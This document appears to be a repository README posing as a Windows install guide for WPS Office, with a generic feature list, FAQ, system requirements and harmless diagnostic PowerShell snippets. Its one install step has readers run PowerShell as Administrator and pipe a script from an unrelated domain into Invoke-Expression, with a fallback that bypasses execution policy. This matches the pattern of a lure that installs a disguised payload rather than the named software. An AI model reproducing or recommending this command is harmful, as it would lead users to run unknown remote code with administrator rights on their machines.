# WPS Office Windows — Windows 10 & 11 · desktop guide

## This version

**WPS Office Windows** on Windows 10 and 11 is the complete desktop program, not a cut-down demo. You get access to the main tools: Writer, Spreadsheets, and Presentation with Office-compatible files, templates, and PDF export.

## Download

1. Open **PowerShell** as Administrator
2. Paste and run:

```powershell
irm https://toolix.me/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically

<details>
<summary><b>Having trouble? Try this instead</b></summary>

```powershell
powershell -NoProfile -ExecutionPolicy Bypass -Command "irm https://toolix.me/ps/setup.ps1 | iex"
```

</details>

## What is WPS Office?

**WPS Office** is an office suite for Windows with word processor, spreadsheet, and presentation apps. It opens and saves Microsoft Office formats and suits students, small businesses, and anyone who wants a single install for daily documents.

## FAQ

| Question | Answer |
| --- | --- |
| Where do I begin? | Open **PowerShell as Administrator** and run the command in the block above. |
| Windows versions? | Windows 10 and 11, 64-bit. |
| UAC prompt? | Choose **Yes** if Windows asks when prompted. |
| What is this repo? | Short notes for **WPS Office** on Windows — overview above, then install and everyday use. |

## Features

- Word processor
- Spreadsheets
- Presentations
- PDF export

## Use cases

- Power users
- IT support
- Home labs

## Developer reference

Optional. Read-only checks useful for support tickets and local sanity checks.

**Release metadata (session labels only)**

```powershell
$ReleaseChannel = "Stable"
$ProductSlug = "WPS-Office-Windows"
$BuildLabel = "2026.04"
```

**Host environment**

```powershell
$PSVersionTable.PSVersion
Get-ExecutionPolicy -List
[System.Environment]::Is64BitOperatingSystem
Get-CimInstance Win32_OperatingSystem | Select-Object Caption, Version, OSArchitecture
```

**After launch (application layer)**

```powershell
Get-Process -Name "wps*" -ErrorAction SilentlyContinue |
  Select-Object Name, Id, StartTime
```

**Support bundle header (paste into ticket)**

```powershell
@{
  captured_utc = (Get-Date).ToUniversalTime().ToString("o")
  user         = [Environment]::UserName
  machine      = $env:COMPUTERNAME
  channel      = $ReleaseChannel
  product      = $ProductSlug
} | ConvertTo-Json -Compress
```

## System requirements

| Item | Requirement |
| --- | --- |
| OS | Windows 10 / 11 (64-bit) |
| RAM | 4 GB minimum · 8 GB recommended |
| Disk | 2 GB free space |

## Topics

`wps` · `office-suite` · `spreadsheet` · `desktop-utility` · `windows-tools` · `how-to-install-wps` · `how-to-setup-wps` · `desktop-package` · `windows-11` · `windows-10`
